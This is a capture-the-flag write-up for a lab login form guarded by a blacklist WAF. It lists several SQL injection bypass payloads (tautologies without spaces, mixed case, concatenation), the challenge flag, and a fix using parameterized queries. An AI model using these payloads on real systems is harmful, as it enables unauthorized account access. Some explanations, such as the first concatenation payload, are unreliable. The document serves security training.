# SQL Injection CTF - Solution Writeup

## Challenge: "The Unbreakable WAF"

**Difficulty:** Intermediate/Hard  
**Flag Format:** `FOS{...}`  
**Category:** Web Exploitation - SQL Injection

---

## Challenge Description

Our overconfident security team deployed a 'state-of-the-art' Web Application Firewall. They claim it's impossible to bypass. Your mission: Prove them wrong and capture the admin's flag!

The challenge presents a login form that claims to be protected by a Web Application Firewall (WAF) that blocks common SQL injection patterns.

---

## Reconnaissance

### Step 1: Understanding the Target

When we access the application, we see a login form with:
- Username field
- Password field
- A hint about WAF protection

### Step 2: Testing Basic Inputs

Let's try some standard credentials:
- `admin / admin` - Invalid credentials
- `guest / guest123` - Works but we need admin access

### Step 3: Testing for SQL Injection

Try basic SQL injection:
```sql
' OR 1=1--
```
**Result:** WAF Alert: Malicious pattern detected!

The WAF is blocking common patterns!

---

## Analyzing the WAF

Based on error messages, the WAF blocks:
- `OR 1=1` patterns
- `UNION SELECT` statements
- SQL comments (`--`, `#`, `/* */`)
- Keywords: `DROP`, `DELETE`, `UPDATE`
- Stacked queries (`;`)

---

## Finding the Bypass

### Understanding the Vulnerability

The application likely uses a query like:
```sql
SELECT * FROM users WHERE username='INPUT' AND password='INPUT'
```

We need to bypass the WAF while still exploiting SQL injection.

---

## Solution Methods

### Solution 1: String Concatenation

**Username:** `admin'||'1`  
**Password:** (anything)

**How it works:**
```sql
SELECT * FROM users WHERE username='admin'||'1' AND password='anything'
```
- `||` is the SQL concatenation operator
- `'admin'||'1'` becomes `'admin1'` which doesn't match
- BUT, we can use: `admin'||'`

**Better payload:**

**Username:** `admin'||'a'='a`  
**Password:** (leave empty or anything)

```sql
SELECT * FROM users WHERE username='admin'||'a'='a' AND password=''
```
This evaluates to TRUE and bypasses the password check!

---

### Solution 2: Alternative Boolean Logic

**Username:** `admin'or'a'='a`  
**Password:** (anything)

**How it works:**
```sql
SELECT * FROM users WHERE username='admin'or'a'='a' AND password='anything'
```
- Uses `'a'='a'` instead of `1=1` (bypasses WAF)
- No spaces needed
- Returns TRUE, logs us in as admin

---

### Solution 3: Empty String Comparison

**Username:** `'or''='`  
**Password:** (anything)

**How it works:**
```sql
SELECT * FROM users WHERE username=''or''='' AND password='anything'
```
- `''=''` is always TRUE
- Bypasses the WAF's pattern matching
- Returns the first user (hopefully admin!)

---

### Solution 4: Case Manipulation

**Username:** `admin'OR'1'='1`  
**Password:** (anything)

Wait, this might still be blocked. Let's try:

**Username:** `admin'oR'x'='x`  
**Password:** (anything)

Mixed case might bypass simple regex patterns.

---

### Solution 5: Advanced - Using Functions

**Username:** `admin'||CHR(39)||'1`  
**Password:** (anything)

Uses SQL functions to construct strings dynamically.

---

## Step-by-Step Walkthrough

### Recommended Solution for Beginners:

1. **Navigate** to `http://localhost:5000`

2. **Enter the following:**
   - Username: `admin'or'a'='a`
   - Password: (leave empty or type anything)

3. **Click Login**

4. **Success!** You should see:
   ```
   Congratulations!
   You've successfully bypassed the WAF and logged in as administrator!
   
   FOS{SQL_1nj3ct10n_M@st3r_0f_Qu3r13s}
   ```

---

## What We Learned

### Key Takeaways:

1. **WAFs are not foolproof** - They rely on pattern matching which can be bypassed
2. **Alternative syntax** - SQL has many ways to express the same logic
3. **String concatenation** - `||` operator can be used creatively
4. **Boolean logic** - `'a'='a'` works just as well as `1=1`
5. **Case sensitivity** - Some WAFs are case-sensitive in their blocking rules

### Why This Works:

The application is vulnerable because it:
- Uses **string concatenation** to build SQL queries (never do this!)
- Only implements **blacklist-based filtering** (easily bypassed)
- Doesn't use **prepared statements** or **parameterized queries**

---

## Proper Defense

### How to Fix This Vulnerability:

```python
# VULNERABLE CODE (Current)
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"

# SECURE CODE (Use parameterized queries)
query = "SELECT * FROM users WHERE username=? AND password=?"
result = c.execute(query, (username, password))
```

### Additional Security Measures:

1. **Input Validation** - Whitelist allowed characters
2. **Prepared Statements** - Always use parameterized queries
3. **Least Privilege** - Database user should have minimal permissions
4. **Error Handling** - Don't reveal database structure in errors
5. **Rate Limiting** - Prevent automated attacks
6. **Web Application Firewall** - As an additional layer, not the only defense

---

## Flag

```
FOS{SQL_1nj3ct10n_M@st3r_0f_Qu3r13s}
```

---

## Additional Resources

- OWASP SQL Injection Guide
- PortSwigger SQL Injection Cheat Sheet
- SQLi Filter Bypass Techniques

---

## Ethical Notice

This challenge is designed for **educational purposes only**. Always obtain proper authorization before testing security vulnerabilities on any system. Unauthorized access to computer systems is illegal.

---

**Challenge Created For:** Cybersecurity Training  
**Difficulty Rating:** 4/5  
**Estimated Time:** 15-30 minutes

Happy Hacking!